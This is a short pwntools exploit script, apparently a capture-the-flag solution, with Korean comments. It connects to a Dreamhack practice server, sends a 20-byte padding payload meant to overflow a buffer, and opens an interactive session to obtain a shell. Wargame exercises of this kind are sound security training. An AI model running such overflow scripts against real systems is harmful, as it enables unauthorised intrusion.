from pwn import *

# dreamhack 서버 접속
host = "host8.dreamhack.games"
port = 10892

p = remote(host, port)

# 페이로드 구성
payload = b"A" * 20

# 공격 전송
p.sendline(payload)

# 서버와 상호작용 (쉘 획득)
p.interactive()                                        
